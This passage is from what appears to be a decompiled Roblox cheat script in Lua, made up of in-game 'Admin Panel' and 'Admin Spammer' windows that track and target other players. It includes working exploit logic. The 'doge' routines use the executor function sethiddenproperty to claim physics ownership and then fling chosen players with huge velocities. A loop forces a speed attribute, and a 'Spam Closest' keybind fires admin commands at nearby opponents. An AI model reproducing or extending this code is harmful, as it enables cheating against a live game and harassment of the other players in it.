          local v_1394 = absoluteSize9.X / scale7
          local v_1395 = absoluteSize9.Y / scale7
          local v_1396 = math.max(1, v_1392.X / scale7 - 16)
          local v_1397 = math.max(1, v_1392.Y / scale7 - 16)
          local v_1398 = math.clamp(v_1394 + v_1393.X / scale7, math.min(200, v_1396), v_1396)
          local v_1399 = math.clamp(v_1395 + v_1393.Y / scale7, math.min(120, v_1397), v_1397)
          local floor11 = math.floor
          pnl_59.Size = UDim2.fromOffset(math.floor(v_1398), floor11(v_1399))
          pnl_59.Position = UDim2.new(
            position53.X.Scale,
            math.floor(position53.X.Offset + (v_1398 - v_1394) * 0.5),
            position53.Y.Scale,
            math.floor(position53.Y.Offset + (v_1399 - v_1395) * 0.5)
          )
        end))
        return pnl_59, pnl_60
      end
      state2.cmdCdRed = Color3.fromRGB(122, 40, 40)
      state2.cmdCdRedHover = Color3.fromRGB(152, 52, 52)
      local function fn_513(p_781, p_782, p_783, p_784, p_785)
        local v_1400 = p_785 and rec_15[p_785] and CarbonTheme[rec_15[p_785]] or nil
        local btn_28 = makeUI("TextButton", {
          Size = UDim2.new(0, p_783, 0, p_783),
          BorderSizePixel = 0,
          Font = CarbonTheme.FontBold,
          Text = v_1400 and "" or p_782,
          TextColor3 = CarbonTheme.Text,
          TextSize = math.floor(p_783 * 0.62),
          Parent = p_781,
        })
        btn_28:SetAttribute("NoCustomFont", true)
        if v_1400 then
          local floor12 = math.floor
          makeUI("ImageLabel", {
            AnchorPoint = Vector2.new(0.5, 0.5),
            Position = UDim2.fromScale(0.5, 0.5),
            Size = UDim2.new(0, math.floor(p_783 * 0.92), 0, floor12(p_783 * 0.92)),
            BackgroundTransparency = 1,
            Image = v_1400,
            ScaleType = Enum.ScaleType.Fit,
            Parent = btn_28,
          })
        end
        bindColor(btn_28, "BackgroundColor3", "Inset")
        roundCorners(btn_28, 5)
        addBorder(btn_28, 1)
        local function fn_512()
          return p_785 and actions._cf273(p_785) > 0
        end
        btn_28.MouseEnter:Connect(function()
          btn_28:SetAttribute("Hov", true)
          animate(
            btn_28,
            0.1,
            { BackgroundColor3 = fn_512() and state2.cmdCdRedHover or CarbonTheme.Hover }
          )
        end)
        btn_28.MouseLeave:Connect(function()
          btn_28:SetAttribute("Hov", false)
          animate(
            btn_28,
            0.1,
            { BackgroundColor3 = fn_512() and state2.cmdCdRed or CarbonTheme.Inset }
          )
        end)
        btn_28.MouseButton1Click:Connect(p_784)
        return btn_28
      end
      state2.dogeAllow = { [7067071961] = true }
      state2.dogeBtns = {}
      state2.dogeFlingOn = true
      state2.dogeName = function()
        return "PlayerName_" .. localPlayer2.Name .. "_Doge"
      end
      state2.dogeHidden = sethiddenproperty or function() end
      state2.dogePaint = function()
        for _, el_265 in ipairs(state2.dogeBtns) do
          if el_265.btn and el_265.btn.Parent then
            el_265.btn.BackgroundColor3 = state2.dogeTarget == el_265.pl and CarbonTheme.Accent or CarbonTheme.Inset
          end
        end
      end
      state2.dogeRoot = function()
        local v_1401 = workspace:FindFirstChild(state2.dogeName())
        if not v_1401 then
          return nil
        end
        return v_1401:FindFirstChild("HumanoidRootPart") or v_1401:FindFirstChildWhichIsA("BasePart")
      end
      state2.dogeSpawn = function()
        local v_1402 = state2.dogeRoot()
        if v_1402 then
          return v_1402
        end
        local character52 = localPlayer2.Character
        local v_1403 = character52 and character52:FindFirstChildOfClass("Humanoid")
        local backpack16 = localPlayer2:FindFirstChildOfClass("Backpack")
        backpack16 = character52 and character52:FindFirstChild("Attack Doge")
          or backpack16 and backpack16:FindFirstChild("Attack Doge")
        if not (backpack16 and v_1403) then
          return nil
        end
        if backpack16.Parent ~= character52 then
          if not actions.equipTool(v_1403, backpack16) then
            return nil
          end
          local v_1404 = os.clock() + 2
          while backpack16.Parent ~= character52 and os.clock() < v_1404 do
            task.wait()
          end
        end
        if not actions.activateTool(backpack16) then
          return nil
        end
        local v_1405 = os.clock() + 5
        local v_1406
        while true do
          runService3.Heartbeat:Wait()
          v_1406 = state2.dogeRoot()
          if not (v_1406 or os.clock() > v_1405) then
            continue
          end
          break
        end
        return v_1406
      end
      state2.dogeClaim = function(target19)
        localPlayer2.ReplicationFocus = workspace
        local v_1407 = os.clock() + 3
        local v_1408 = nil
        while true do
          runService3.Heartbeat:Wait()
          state2.dogeHidden(localPlayer2, "SimulationRadius", math.huge)
          if not target19.Parent then
            return
          else
            local position54 = target19.Position
            if position54.Magnitude > 5 and v_1408 and (position54 - v_1408).Magnitude < 1 then
              break
            end
            if v_1407 < os.clock() then
              break
            end
            v_1408 = position54
          end
        end
        local v_1409 = localPlayer2.Character and localPlayer2.Character:FindFirstChild("HumanoidRootPart")
        if v_1409 and target19.Parent then
          v_1409.CFrame = CFrame.new(target19.Position + Vector3.new(0, 3, 0))
        end
      end
      state2.dogeFire = function(player, p_786)
        if type(sethiddenproperty) ~= "function" then
          return false
        end
        local v_1410 = state2.dogeSpawn()
        local v_1411 = player.Character and player.Character:FindFirstChild("HumanoidRootPart")
        if not (v_1410 and v_1411) then
          return false
        end
        if state2.dogeRun ~= p_786 then
          return false
        end
        state2.dogeClaim(v_1410)
        local num_119 = 0.1
        while state2.dogeRun == p_786 and v_1410.Parent and v_1411.Parent do
          runService3.Heartbeat:Wait()
          state2.dogeHidden(localPlayer2, "SimulationRadius", math.huge)
          state2.dogeHidden(v_1410, "PhysicsRepRootPart", v_1411)
          v_1410.CFrame = v_1411.CFrame
          if state2.dogeFlingOn then
            local assemblyLinearVelocity7 = v_1410.AssemblyLinearVelocity
            v_1410.AssemblyLinearVelocity = assemblyLinearVelocity7 * 10000 + Vector3.new(0, 10000, 0)
            runService3.RenderStepped:Wait()
            if v_1410.Parent then
              v_1410.AssemblyLinearVelocity = assemblyLinearVelocity7
            end
            runService3.Stepped:Wait()
            if v_1410.Parent then
              v_1410.AssemblyLinearVelocity = assemblyLinearVelocity7
                + Vector3.new(0, num_119, 0)
              num_119 = -num_119
            end
          end
        end
        if v_1410.Parent then
          state2.dogeHidden(v_1410, "PhysicsRepRootPart", nil)
        end
        localPlayer2.ReplicationFocus = nil
        if state2.dogeRun == p_786 then
          state2.dogeRun = nil
          state2.dogeTarget = nil
          state2.dogePaint()
        end
        return true
      end
      task.spawn(function()
        while running2 do
          if localPlayer2:GetAttribute("BackroomsEventSpeed") ~= 250 then
            local function fn_514()
              localPlayer2:SetAttribute("BackroomsEventSpeed", 250)
            end
            fn_514()
          end
          task.wait(0.5)
        end
      end)
      actions._cf366 = function(p_787)
        state2.dogeRun = nil
        if state2.dogeTarget == p_787 then
          state2.dogeTarget = nil
          state2.dogePaint()
          return
        end
        state2.dogeTarget = p_787
        state2.dogePaint()
        local tbl_192 = {}
        state2.dogeRun = tbl_192
        task.spawn(function()
          state2.dogeFire(p_787, tbl_192)
        end)
      end
      local function fn_519()
        local v_1412 = #tbl_62 + (state2.dogeAllow[localPlayer2.UserId] and 1 or 0)
        local v_1413 = v_1412 * 34 + (v_1412 - 1) * 4
        local v_1414, v_1415 = fn_511("Admin Panel", v_1413 + 238)
        v_1296 = v_1414
        state2.adminCmdBtns = {}
        state2.apRows = {}
        local tbl_193 = {}
        local v_1416 = setmetatable({}, { __mode = "k" })
        local function fn_515(p_788)
          local pnl_63 = makeUI("Frame", {
            Size = UDim2.new(1, 0, 0, 58),
            LayoutOrder = actions._cf358(p_788),
            BorderSizePixel = 0,
            Parent = v_1415,
          })
          bindColor(pnl_63, "BackgroundColor3", "Raised")
          roundCorners(pnl_63, 6)
          addBorder(pnl_63, 1)
          roundCorners(
            makeUI("ImageLabel", {
              Size = UDim2.new(0, 34, 0, 34),
              Position = UDim2.new(0, 6, 0.5, -17),
              BackgroundTransparency = 1,
              Image = actions._cf364(p_788),
              ScaleType = Enum.ScaleType.Fit,
              Parent = pnl_63,
            }),
            17
          )
          local pnl_64 = makeUI("Frame", {
            Size = UDim2.new(0, 9, 0, 9),
            Position = UDim2.new(0, 32, 0.5, 8),
            BorderSizePixel = 0,
            BackgroundColor3 = Color3.fromRGB(110, 110, 118),
            ZIndex = 3,
            Parent = pnl_63,
          })
          roundCorners(pnl_64, 5)
          local lbl_17 = makeUI("TextLabel", {
            Position = UDim2.new(0, 46, 0, 3),
            Size = UDim2.new(1, -v_1413 - 20, 0, 14),
            BackgroundTransparency = 1,
            Font = CarbonTheme.FontBold,
            Text = p_788.DisplayName,
            TextColor3 = CarbonTheme.Text,
            TextSize = 13,
            TextXAlignment = Enum.TextXAlignment.Left,
            TextTruncate = Enum.TextTruncate.AtEnd,
            Parent = pnl_63,
          })
          local lbl_18 = makeUI("TextLabel", {
            Position = UDim2.new(0, 46, 0, 16),
            Size = UDim2.new(1, -v_1413 - 60, 0, 11),
            BackgroundTransparency = 1,
            Font = CarbonTheme.Font,
            Text = "",
            TextColor3 = CarbonTheme.SubText,
            TextSize = 10,
            TextXAlignment = Enum.TextXAlignment.Left,
            TextTruncate = Enum.TextTruncate.AtEnd,
            Parent = pnl_63,
          })
          local lbl_19 = makeUI("TextLabel", {
            Position = UDim2.new(0, 46, 0, 27),
            Size = UDim2.new(1, -v_1413 - 60, 0, 11),
            BackgroundTransparency = 1,
            Font = CarbonTheme.FontBold,
            Text = "",
            TextColor3 = CarbonTheme.Accent2,
            TextSize = 10,
            TextXAlignment = Enum.TextXAlignment.Left,
            TextTruncate = Enum.TextTruncate.AtEnd,
            Parent = pnl_63,
          })
          makeUI("TextLabel", {
            Name = "PlayerJoinOrder",
            Position = UDim2.new(0, 46, 0, 40),
            Size = UDim2.new(1, -v_1413 - 60, 0, 13),
            BackgroundTransparency = 1,
            Font = CarbonTheme.FontMed,
            Text = actions._cf359(p_788),
            TextColor3 = CarbonTheme.Text,
            TextSize = 10,
            TextXAlignment = Enum.TextXAlignment.Left,
            TextTruncate = Enum.TextTruncate.AtEnd,
            Parent = pnl_63,
          })
          local pnl_65 = makeUI("Frame", {
            AnchorPoint = Vector2.new(1, 0.5),
            Position = UDim2.new(1, -6, 0.5, 0),
            Size = UDim2.new(0, v_1413, 1, 0),
            BackgroundTransparency = 1,
            Parent = pnl_63,
          })
          makeUI("UIListLayout", {
            FillDirection = Enum.FillDirection.Horizontal,
            HorizontalAlignment = Enum.HorizontalAlignment.Right,
            VerticalAlignment = Enum.VerticalAlignment.Center,
            Padding = UDim.new(0, 4),
            Parent = pnl_65,
          })
          for _, el_266 in ipairs(tbl_62) do
            state2.adminCmdBtns[#state2.adminCmdBtns + 1] = {
              btn = fn_513(pnl_65, rec_14[el_266] or el_266:sub(1, 2), 34, function()
                actions._cf274(p_788, el_266)
              end, el_266),
              cmd = el_266,
            }
          end
          if state2.dogeAllow[localPlayer2.UserId] then
            local v_1417 = fn_513(pnl_65, state2.dogeIcon, 34, function()
              actions._cf366(p_788)
            end, "doge")
            v_1417.BackgroundColor3 = state2.dogeTarget == p_788 and CarbonTheme.Accent or CarbonTheme.Inset
            state2.dogeBtns[#state2.dogeBtns + 1] = { btn = v_1417, pl = p_788 }
          end
          return {
            row = pnl_63,
            dot = pnl_64,
            name = lbl_17,
            stat = lbl_18,
            badge = lbl_19,
            pl = p_788,
          }
        end
        local function fn_516()
          if not running2 or not v_1414.Parent then
            return
          end
          for idx_73 = #state2.apRows, 1, -1 do
            local v_1418 = state2.apRows[idx_73]
            if v_1416[v_1418.pl] or not v_1418.pl.Parent or not v_1418.row.Parent then
              v_1418.row:Destroy()
              tbl_193[v_1418.pl] = nil
              table.remove(state2.apRows, idx_73)
            end
          end
          for _, el_267 in ipairs({ state2.adminCmdBtns, state2.dogeBtns }) do
            for idx_74 = #el_267, 1, -1 do
              if not el_267[idx_74].btn.Parent then
                table.remove(el_267, idx_74)
              end
            end
          end
          for _, el_268 in ipairs(state2.cachedPlayers) do
            if el_268 ~= localPlayer2 and el_268.Parent and not v_1416[el_268] and not tbl_193[el_268] then
              local v_1419 = fn_515(el_268)
              tbl_193[el_268] = v_1419
              state2.apRows[#state2.apRows + 1] = v_1419
            end
          end
        end
        state2.apWin = v_1414
        state2.apRefresh = function()
          if not v_1414.Visible then
            return
          end
          local apRows2 = state2.apRows
          if not apRows2 or #apRows2 == 0 then
            return
          end
          local v_1420 = actions.playerAttributes()
          local inBase4 = state2.inBase
          local plrMoving2 = state2.plrMoving
          for idx_75 = #apRows2, 1, -1 do
            local v_1421 = apRows2[idx_75]
            local pl2 = v_1421.pl
            local v_1422 = v_1416[pl2]
            local v_1423
            if v_1422 then
              v_1423 = v_1422
            else
              v_1423 = not (v_1421.row.Parent and pl2.Parent)
            end
            if v_1423 then
              if v_1421.row.Parent then
                v_1421.row:Destroy()
              end
              tbl_193[pl2] = nil
              table.remove(apRows2, idx_75)
            else
              local v_1424 = plrMoving2[pl2] == true
              local v_1425 = v_1424 and Color3.fromRGB(90, 225, 120)
                or Color3.fromRGB(110, 110, 118)
              if v_1421.dot.BackgroundColor3 ~= v_1425 then
                v_1421.dot.BackgroundColor3 = v_1425
              end
              local v_1426 = "@" .. pl2.Name
              if v_1421.stat.Text ~= v_1426 then
                v_1421.stat.Text = v_1426
              end
              local espRed2 = actions._cf195(CarbonTheme.Accent2, state2.espFallback2)
              local v_1427
              if inBase4[pl2] then
                v_1427 = state2.warnIcon .. "IN YOUR BASE"
                espRed2 = state2.espRed
              else
                local tbl_194 = { v_1424 and "MOVING" or "IDLE" }
                if actions.isCharacterHidden(pl2.Character) then
                  tbl_194[#tbl_194 + 1] = "INVISIBLE"
                end
                if v_1420[pl2] then
                  tbl_194[#tbl_194 + 1] = v_1420[pl2]
                end
                if actions._cf363(pl2) then
                  tbl_194[#tbl_194 + 1] = "JUST JOINED"
                end
                if pl2:GetAttribute("Stealing") ~= nil then
                  tbl_194[#tbl_194 + 1] = "STEALING"
                end
                v_1427 = table.concat(tbl_194, "   ")
              end
              if v_1421.badge.Text ~= v_1427 then
                v_1421.badge.Text = v_1427
              end
              if v_1421.badge.TextColor3 ~= espRed2 then
                v_1421.badge.TextColor3 = espRed2
              end
              local v_1428 = inBase4[pl2] and Color3.fromRGB(70, 30, 34) or CarbonTheme.Raised
              if v_1421.row.BackgroundColor3 ~= v_1428 then
                v_1421.row.BackgroundColor3 = v_1428
              end
            end
          end
        end
        if settings.adminPanelOpen then
          fn_516()
        end
        task.spawn(function()
          while running2 do
            if v_1414.Visible then
              local function fn_517()
                local adminCmdBtns2 = state2.adminCmdBtns
                for idx_76 = #adminCmdBtns2, 1, -1 do
                  local v_1429 = adminCmdBtns2[idx_76]
                  if not (v_1429.btn and v_1429.btn.Parent) then
                    table.remove(adminCmdBtns2, idx_76)
                  else
                    local v_1430 = v_1429.btn:GetAttribute("Hov")
                    local btn2 = v_1429.btn
                    local v_1431 = actions._cf273(v_1429.cmd) > 0
                    local v_1432
                    if v_1431 then
                      v_1432 = v_1430 and state2.cmdCdRedHover or state2.cmdCdRed
                    else
                      v_1432 = v_1431
                    end
                    v_1432 = v_1432 or v_1430 and CarbonTheme.Hover or CarbonTheme.Inset
                    btn2.BackgroundColor3 = v_1432
                  end
                end
              end
              fn_517()
              state2.apRefresh()
            end
            task.wait(0.2)
          end
        end)
        v_1414.Visible = settings.adminPanelOpen
        trackConnection2(v_1414:GetPropertyChangedSignal("Visible"):Connect(function()
          settings.adminPanelOpen = v_1414.Visible
          if v_1298 then
            v_1298:Set(v_1414.Visible, false)
          end
          if persistState then
            persistState()
          end
          if v_1414.Visible then
            do
              fn_516()
              state2.apRefresh()
            end
          end
        end))
        local flag_102 = false
        local function fn_518()
          local v_1433 = flag_102
          local v_1434
          if flag_102 then
            v_1434 = v_1433
          else
            v_1434 = not running2
          end
          if v_1434 or not v_1414.Parent then
            return
          end
          flag_102 = true
          task.delay(0.75, function()
            flag_102 = false
            if running2 and v_1414.Parent and v_1414.Visible then
              fn_516()
              state2.apRefresh()
            end
          end)
        end
        trackConnection2(players2.PlayerAdded:Connect(function(p_789)
          v_1416[p_789] = nil
          fn_518()
        end))
        trackConnection2(players2.PlayerRemoving:Connect(function(p_790)
          v_1416[p_790] = true
          fn_518()
        end))
      end
      fn_519()
      local function fn_528()
        local v_1435, v_1436 = fn_511("Admin Spammer", 320)
        v_1297 = v_1435
        local num_120 = 1
        local function fn_520(p_791, p_792)
          for _, el_269 in ipairs({ "Spam1Cmds", "Spam2Cmds" }) do
            local v_1437 = settings[v_334.key(el_269)]
            for idx_77 = #v_1437, 1, -1 do
              if v_1437[idx_77] == p_791 then
                table.remove(v_1437, idx_77)
              end
            end
          end
          if p_792 == 1 then
            settings.spam1Cmds[#settings.spam1Cmds + 1] = p_791
          elseif p_792 == 2 then
            settings.spam2Cmds[#settings.spam2Cmds + 1] = p_791
          end
        end
        local btn_29 = makeUI("TextButton", {
          Size = UDim2.new(1, 0, 0, 26),
          BorderSizePixel = 0,
          Font = CarbonTheme.FontBold,
          Text = "Configure Commands  v",
          TextColor3 = CarbonTheme.Text,
          TextSize = 11,
          Parent = v_1436,
        })
        bindColor(btn_29, "BackgroundColor3", "Inset")
        roundCorners(btn_29, 8)
        addBorder(btn_29, 1)
        local pnl_66 = makeUI("Frame", {
          Size = UDim2.new(1, 0, 0, 0),
          AutomaticSize = Enum.AutomaticSize.Y,
          BackgroundTransparency = 1,
          Visible = false,
          Parent = v_1436,
        })
        makeUI(
          "UIListLayout",
          { Padding = UDim.new(0, 3), SortOrder = Enum.SortOrder.LayoutOrder, Parent = pnl_66 }
        )
        local function fn_523(p_793)
          local pnl_67 = makeUI(
            "Frame",
            { Size = UDim2.new(1, 0, 0, 30), BackgroundTransparency = 1, Parent = pnl_66 }
          )
          makeUI("TextLabel", {
            Size = UDim2.new(1, -88, 1, 0),
            Position = UDim2.new(0, 8, 0, 0),
            BackgroundTransparency = 1,
            Font = CarbonTheme.FontMed,
            Text = p_793,
            TextColor3 = CarbonTheme.Text,
            TextSize = 12,
            TextXAlignment = Enum.TextXAlignment.Left,
            Parent = pnl_67,
          })
          local btn_30 = makeUI("TextButton", {
            AnchorPoint = Vector2.new(1, 0.5),
            Position = UDim2.new(1, -40, 0.5, 0),
            Size = UDim2.new(0, 36, 0, 26),
            BorderSizePixel = 0,
            Font = CarbonTheme.FontBold,
            Text = "1",
            TextColor3 = CarbonTheme.Text,
            TextSize = 13,
            Parent = pnl_67,
          })
          btn_30:SetAttribute("NoCustomFont", true)
          roundCorners(btn_30, 6)
          addBorder(btn_30, 1)
          local btn_31 = makeUI("TextButton", {
            AnchorPoint = Vector2.new(1, 0.5),
            Position = UDim2.new(1, -2, 0.5, 0),
            Size = UDim2.new(0, 36, 0, 26),
            BorderSizePixel = 0,
            Font = CarbonTheme.FontBold,
            Text = "2",
            TextColor3 = CarbonTheme.Text,
            TextSize = 13,
            Parent = pnl_67,
          })
          btn_31:SetAttribute("NoCustomFont", true)
          roundCorners(btn_31, 6)
          addBorder(btn_31, 1)
          local function fn_521()
            for _, el_270 in ipairs(settings.spam1Cmds) do
              if el_270 == p_793 then
                return 1
              end
            end
            for _, el_271 in ipairs(settings.spam2Cmds) do
              if el_271 == p_793 then
                return 2
              end
            end
            return 0
          end
          local function fn_522()
            local v_1438 = fn_521()
            btn_30.BackgroundColor3 = v_1438 == 1 and CarbonTheme.Accent or CarbonTheme.Inset
            btn_31.BackgroundColor3 = v_1438 == 2 and CarbonTheme.Accent or CarbonTheme.Inset
          end
          trackConnection2(btn_30.MouseButton1Click:Connect(function()
            local v_1439 = fn_520
            local num_121 = 1
            v_1439(p_793, fn_521() == num_121 and 0 or 1)
            fn_522()
          end))
          trackConnection2(btn_31.MouseButton1Click:Connect(function()
            local v_1440 = fn_520
            local num_122 = 2
            v_1440(p_793, fn_521() == num_122 and 0 or 2)
            fn_522()
          end))
          fn_522()
        end
        local flag_103 = false
        local function fn_524()
          if flag_103 then
            return
          end
          flag_103 = true
          for _, el_272 in ipairs(tbl_61) do
            fn_523(el_272)
          end
        end
        trackConnection2(btn_29.MouseButton1Click:Connect(function()
          pnl_66.Visible = not pnl_66.Visible
          if pnl_66.Visible then
            fn_524()
          end
          btn_29.Text = pnl_66.Visible and "Configure Commands  ^" or "Configure Commands  v"
        end))
        makeUI("Frame", {
          Size = UDim2.new(1, 0, 0, 1),
          BackgroundColor3 = CarbonTheme.Stroke,
          BorderSizePixel = 0,
          Parent = v_1436,
        })
        local pnl_68 = makeUI("Frame", {
          Size = UDim2.new(1, 0, 0, 0),
          AutomaticSize = Enum.AutomaticSize.Y,
          BackgroundTransparency = 1,
          Parent = v_1436,
        })
        makeUI(
          "UIListLayout",
          { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder, Parent = pnl_68 }
        )
        state2.asRows = {}
        local tbl_195 = {}
        local v_1441 = setmetatable({}, { __mode = "k" })
        local function fn_525()
          if not running2 or not v_1435.Parent then
            return
          end
          for idx_78 = #state2.asRows, 1, -1 do
            local v_1442 = state2.asRows[idx_78]
            if v_1441[v_1442.pl] or not v_1442.pl.Parent or not v_1442.row.Parent then
              v_1442.row:Destroy()
              tbl_195[v_1442.pl] = nil
              table.remove(state2.asRows, idx_78)
            end
          end
          for _, el_273 in ipairs(state2.cachedPlayers) do
            if el_273 ~= localPlayer2 and el_273.Parent and not v_1441[el_273] and not tbl_195[el_273] then
              local btn_32 = makeUI("TextButton", {
                Size = UDim2.new(1, 0, 0, 58),
                LayoutOrder = actions._cf358(el_273),
                BorderSizePixel = 0,
                AutoButtonColor = false,
                Text = "",
                Parent = pnl_68,
              })
              bindColor(btn_32, "BackgroundColor3", "Raised")
              roundCorners(btn_32, 8)
              addBorder(btn_32, 1)
              roundCorners(
                makeUI("ImageLabel", {
                  Size = UDim2.new(0, 34, 0, 34),
                  Position = UDim2.new(0, 8, 0.5, -17),
                  BackgroundTransparency = 1,
                  Image = actions._cf364(el_273),
                  ScaleType = Enum.ScaleType.Fit,
                  Parent = btn_32,
                }),
                17
              )
              local pnl_69 = makeUI("Frame", {
                Size = UDim2.new(0, 9, 0, 9),
                Position = UDim2.new(0, 31, 0.5, 6),
                BorderSizePixel = 0,
                BackgroundColor3 = Color3.fromRGB(110, 110, 118),
                ZIndex = 3,
                Parent = btn_32,
              })
              roundCorners(pnl_69, 5)
              makeUI("TextLabel", {
                Size = UDim2.new(1, -54, 0, 15),
                Position = UDim2.new(0, 46, 0, 3),
                BackgroundTransparency = 1,
                Font = CarbonTheme.FontBold,
                Text = el_273.DisplayName,
                TextColor3 = CarbonTheme.Text,
                TextSize = 14,
                TextXAlignment = Enum.TextXAlignment.Left,
                TextTruncate = Enum.TextTruncate.AtEnd,
                Parent = btn_32,
              })
              local lbl_20 = makeUI("TextLabel", {
                Size = UDim2.new(1, -54, 0, 11),
                Position = UDim2.new(0, 46, 0, 16),
                BackgroundTransparency = 1,
                Font = CarbonTheme.Font,
                Text = "@" .. el_273.Name,
                TextColor3 = CarbonTheme.SubText,
                TextSize = 11,
                TextXAlignment = Enum.TextXAlignment.Left,
                TextTruncate = Enum.TextTruncate.AtEnd,
                Parent = btn_32,
              })
              local lbl_21 = makeUI("TextLabel", {
                Size = UDim2.new(1, -54, 0, 11),
                Position = UDim2.new(0, 46, 0, 27),
                BackgroundTransparency = 1,
                Font = CarbonTheme.FontBold,
                Text = "",
                TextColor3 = CarbonTheme.Accent2,
                TextSize = 10,
                TextXAlignment = Enum.TextXAlignment.Left,
                TextTruncate = Enum.TextTruncate.AtEnd,
                Parent = btn_32,
              })
              makeUI("TextLabel", {
                Name = "PlayerJoinOrder",
                Size = UDim2.new(1, -54, 0, 13),
                Position = UDim2.new(0, 46, 0, 40),
                BackgroundTransparency = 1,
                Font = CarbonTheme.FontMed,
                Text = actions._cf359(el_273),
                TextColor3 = CarbonTheme.Text,
                TextSize = 11,
                TextXAlignment = Enum.TextXAlignment.Left,
                TextTruncate = Enum.TextTruncate.AtEnd,
                Parent = btn_32,
              })
              local rec_73 = {
                row = btn_32,
                dot = pnl_69,
                stat = lbl_20,
                badge = lbl_21,
                pl = el_273,
                base = CarbonTheme.Raised,
              }
              btn_32.MouseEnter:Connect(function()
                animate(btn_32, 0.1, { BackgroundColor3 = CarbonTheme.Hover })
              end)
              btn_32.MouseLeave:Connect(function()
                animate(btn_32, 0.1, { BackgroundColor3 = rec_73.base })
              end)
              btn_32.MouseButton1Click:Connect(function()
                if num_120 == 1 then
                  actions._cf271(el_273, settings.spam1Cmds)
                  num_120 = 2
                else
                  actions._cf271(el_273, settings.spam2Cmds)
                  num_120 = 1
                end
              end)
              state2.asRows[#state2.asRows + 1] = rec_73
              tbl_195[el_273] = rec_73
            end
          end
        end
        state2.asWin = v_1435
        state2.asRefresh = function()
          if not v_1435.Visible then
            return
          end
          local asRows2 = state2.asRows
          if not asRows2 or #asRows2 == 0 then
            return
          end
          local v_1443 = actions.playerAttributes()
          local inBase5 = state2.inBase
          local plrMoving3 = state2.plrMoving
          local num_123 = 3
          local v_1444 = math.floor(tick() * num_123) % 2 == 0
          for idx_79 = #asRows2, 1, -1 do
            local v_1445 = asRows2[idx_79]
            local pl3 = v_1445.pl
            local v_1446 = v_1441[pl3]
            if not v_1446 then
              v_1446 = not (v_1445.row.Parent and pl3.Parent)
            end
            if v_1446 then
              if v_1445.row.Parent then
                v_1445.row:Destroy()
              end
              tbl_195[pl3] = nil
              table.remove(asRows2, idx_79)
            else
              local v_1447 = inBase5[pl3] == true
              local v_1448 = plrMoving3[pl3] == true
              local v_1449 = v_1448 and Color3.fromRGB(90, 225, 90) or Color3.fromRGB(110, 110, 118)
              if v_1445.dot.BackgroundColor3 ~= v_1449 then
                v_1445.dot.BackgroundColor3 = v_1449
              end
              local v_1450 = "@" .. pl3.Name
              if v_1445.stat.Text ~= v_1450 then
                v_1445.stat.Text = v_1450
              end
              local v_1451 = actions._cf195(CarbonTheme.Accent2, state2.espFallback2)
              local v_1452
              if v_1447 then
                v_1452 = state2.warnIcon .. "IN YOUR BASE   SPAM THIS ONE"
                v_1451 = v_1444 and state2.espRed or Color3.fromRGB(255, 190, 90)
              else
                local tbl_196 = { v_1448 and "MOVING" or "IDLE" }
                if actions.isCharacterHidden(pl3.Character) then
                  tbl_196[#tbl_196 + 1] = "INVISIBLE"
                end
                if v_1443[pl3] then
                  tbl_196[#tbl_196 + 1] = v_1443[pl3]
                end
                if actions._cf363(pl3) then
                  tbl_196[#tbl_196 + 1] = "JUST JOINED"
                end
                if pl3:GetAttribute("Stealing") ~= nil then
                  tbl_196[#tbl_196 + 1] = "STEALING"
                end
                v_1452 = table.concat(tbl_196, "   ")
              end
              if v_1445.badge.Text ~= v_1452 then
                v_1445.badge.Text = v_1452
              end
              if v_1445.badge.TextColor3 ~= v_1451 then
                v_1445.badge.TextColor3 = v_1451
              end
              local v_1453 = v_1447 and Color3.fromRGB(70, 22, 34) or CarbonTheme.Raised
              if v_1445.base ~= v_1453 then
                v_1445.base = v_1453
                v_1445.row.BackgroundColor3 = v_1453
              end
              local v_1454 = v_1447 and -100000 + actions._cf358(pl3)
                or actions._cf358(pl3)
              if v_1445.row.LayoutOrder ~= v_1454 then
                v_1445.row.LayoutOrder = v_1454
              end
            end
          end
        end
        task.spawn(function()
          while running2 do
            task.wait(0.2)
            if v_1435.Visible then
              state2.asRefresh()
            end
          end
        end)
        if settings.adminSpammerOpen then
          fn_525()
        end
        makeUI(
          "Frame",
          { Size = UDim2.new(1, 0, 0, 40), BackgroundTransparency = 1, Parent = v_1436 }
        )
        local btn_33 = makeUI("TextButton", {
          AnchorPoint = Vector2.new(0.5, 1),
          Position = UDim2.new(0.5, 0, 1, -6),
          Size = UDim2.new(1, -16, 0, 32),
          BorderSizePixel = 0,
          ZIndex = 4,
          Font = CarbonTheme.FontBold,
          Text = "Spam Closest",
          TextColor3 = CarbonTheme.Text,
          TextSize = 12,
          Parent = v_1435,
        })
        bindColor(btn_33, "BackgroundColor3", "Inset")
        roundCorners(btn_33, 9)
        addBorder(btn_33, 1.2, true)
        local onT93 = function()
          local v_1455 = actions.enemyRanking(1)[1]
          if not v_1455 then
            return
          end
          if num_120 == 1 then
            actions._cf271(v_1455, settings.spam1Cmds)
            num_120 = 2
          else
            actions._cf271(v_1455, settings.spam2Cmds)
            num_120 = 1
          end
        end
        local binding6 = { key = nil, fn = onT93, name = "Spam Closest" }
        local str_60 = "table"
        local v_1456 = type(tbl_35.pillKeys) == str_60 and tbl_35.pillKeys["Spam Closest"] or nil
        if v_1456 then
          local function fn_526()
            return keyCodes[v_1456]
          end
          local v_1457 = fn_526()
          if v_1457 then
            binding6.key = v_1457
          end
        end
        tbl_37[#tbl_37 + 1] = binding6
        local getKey3 = function()
          return "Spam Closest" .. (binding6.key and "  [" .. binding6.key.Name:sub(1, 4) .. "]" or "")
        end
        btn_33.Text = getKey3()
        trackConnection2(btn_33.MouseEnter:Connect(function()
          animate(btn_33, 0.1, { BackgroundColor3 = CarbonTheme.Hover })
        end))
        trackConnection2(btn_33.MouseLeave:Connect(function()
          animate(btn_33, 0.1, { BackgroundColor3 = CarbonTheme.Inset })
        end))
        trackConnection2(btn_33.MouseButton1Click:Connect(onT93))
        local flag_104 = false
        local v_1458 = nil
        trackConnection2(btn_33.MouseButton2Click:Connect(function()
          if flag_104 then
            v_1458()
            return
          end
          flag_104 = true
          flag_19 = true
          btn_33.Text = "Spam Closest  [...]"
          v_1458 = listenForKey(function(p_794, p_795)
            flag_104 = false
            v_1458 = nil
            if not p_795 then
              binding6.key = p_794
              if persistState then
                persistState()
              end
            end
            btn_33.Text = getKey3()
            task.defer(function()
              flag_19 = false
            end)
          end)
        end))
        v_1435.Visible = settings.adminSpammerOpen
        trackConnection2(v_1435:GetPropertyChangedSignal("Visible"):Connect(function()
          settings.adminSpammerOpen = v_1435.Visible
          if v_1299 then
            v_1299:Set(v_1435.Visible, false)
          end
